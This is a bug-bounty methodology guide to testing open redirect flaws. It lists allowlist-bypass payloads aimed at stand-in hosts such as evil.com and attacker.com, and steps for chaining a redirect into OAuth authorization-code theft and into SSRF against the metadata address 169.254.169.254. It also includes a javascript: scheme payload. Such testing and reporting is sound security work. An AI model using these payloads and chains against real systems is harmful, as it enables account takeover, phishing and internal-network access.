# Open Redirect

## Overview
Open redirect allows an attacker to redirect users to arbitrary external URLs via a parameter controlled in the application's URL. On its own it's a P4/low, but it becomes high-impact when chained with OAuth token theft, phishing, or SSRF bypass.

---

## Why It Happens
- Redirect target taken directly from user-controlled parameters (`?next=`, `?url=`, `?redirect=`)
- Validation only checks if the value *starts with* or *contains* an allowed domain
- Allowlist bypass via URL confusion techniques

---

## Testing Mindset
- Open redirects are rarely P2+ on their own — your goal is to chain them
- The most valuable chain: OAuth flow uses open redirect → steal authorization code
- Second most valuable: use open redirect to bypass SSRF allowlists
- Triage programs often have "open redirect is OOS unless chained" — always attempt to chain

---

## Where To Test
- Post-login redirect: `?next=`, `?return=`, `?redirect_to=`
- OAuth callback: `redirect_uri=`
- Email unsubscribe / confirmation links
- Post-logout redirect
- Download/attachment redirect links
- Error page redirects
- Payment success/cancel redirect URLs
- SSO `RelayState` parameter

---

## Testing Methodology

### Step 1 — Find Redirect Parameters
- Search all requests for: `next`, `url`, `redirect`, `return`, `returnUrl`, `continue`, `goto`, `target`, `dest`, `destination`, `forward`, `callback`, `successUrl`, `cancelUrl`
- Param Miner to discover hidden redirect parameters

### Step 2 — Basic Test
```
?next=https://evil.com
?redirect=//evil.com
?url=https://evil.com
```
Does the browser redirect to `evil.com`?

### Step 3 — Bypass Allowlist Validation

**Domain confusion:**
```
https://allowed.com.evil.com/
https://evil.com/allowed.com
https://evil.com?allowed.com
https://allowed.com@evil.com/
https://allowed.com%40evil.com/
```

**Protocol variations:**
```
//evil.com
\/\/evil.com
/\/evil.com
```

**URL encoding:**
```
%2F%2Fevil.com
%252F%252Fevil.com (double encoded)
```

**Unicode / special chars:**
```
https://evil。com  (Unicode fullstop)
https://ⓔⓥⓘⓛ.com
```

**Path confusion:**
```
https://target.com/redirect?url=https://evil.com%2F..%2F
```

**Parameter pollution:**
```
?redirect=allowed.com&redirect=evil.com
```

### Step 4 — Chain with OAuth (Highest Value)
1. Find OAuth flow using `redirect_uri` parameter
2. Find an open redirect on the same domain
3. Set `redirect_uri=https://target.com/redirect?next=https://evil.com`
4. If server validates only the domain of `redirect_uri` but not the full path, auth code is forwarded to evil.com
5. Capture the `code` parameter = account takeover

### Step 5 — Chain with SSRF Allowlist Bypass
- App allows fetching from `https://cdn.target.com`
- Set fetch URL to `https://cdn.target.com/redirect?url=http://169.254.169.254/`
- Server follows the redirect chain → SSRF

---

## Practical Test Cases

- `?next=https://evil.com` — immediate redirect?
- `?next=//evil.com` — protocol-relative redirect?
- `?return=https://target.com.evil.com/` — subdomain confusion?
- `?url=https://target.com@evil.com/` — `@` bypass?
- OAuth: `redirect_uri=https://target.com/open-redirect?url=https://attacker.com`
- `?next=%2F%2Fevil.com` — URL-encoded `//`?
- Logout redirect: `POST /logout` with `next=https://evil.com` in body
- Double URL encode: `?next=https%3A%2F%2Fevil.com`

---

## Burp Suite Testing

- **Proxy**: intercept redirect responses (3xx), check `Location` header
- **Repeater**: test each bypass variant
- **Scanner**: detects basic open redirects automatically

---

## Automation Ideas

- `gf redirect` — gf pattern to grep for redirect parameters from URL lists
- `openredirex` — automated open redirect testing
- `ffuf` with redirect parameter wordlist
- Combine with `waybackurls` to find historical redirect parameters

---

## Common Developer Mistakes

- `startsWith('https://target.com')` check — bypassed with `https://target.com.evil.com`
- `contains('target.com')` check — bypassed with `target.com.evil.com` or `@target.com`
- Whitelisting the path `/redirect` but not validating the `url` parameter within it
- Accepting `//evil.com` as a "relative" URL

---

## Real Bug Bounty Scenarios

- **OAuth + open redirect**: `redirect_uri=https://app.target.com/auth/callback?next=https://evil.com` — allowed because domain matches; auth code forwarded in redirect
- **SSRF allowlist bypass**: webhook URL validated against `*.target.com`; used open redirect at `static.target.com/go?url=http://169.254.169.254/`
- **Phishing with legitimacy**: login page has `?returnUrl=https://evil.com` — users see `target.com` in the URL bar before being redirected to phishing page

---

## Chaining Opportunities

- **Open Redirect + OAuth → Account Takeover** (highest value)
- **Open Redirect + SSRF allowlist bypass**
- **Open Redirect + Phishing** (lower severity but demonstrable)
- **Open Redirect + XSS**: `?next=javascript:alert(1)` if scheme not validated

---

## Reporting Notes

- **Impact**: always demonstrate the chain — standalone redirect is P4 at most
- **Evidence**: request showing redirect to external domain; for OAuth chain, show how auth code is captured
- **Severity**: P4 standalone; P2 with OAuth chain or SSRF bypass; P1 if leading to full ATO
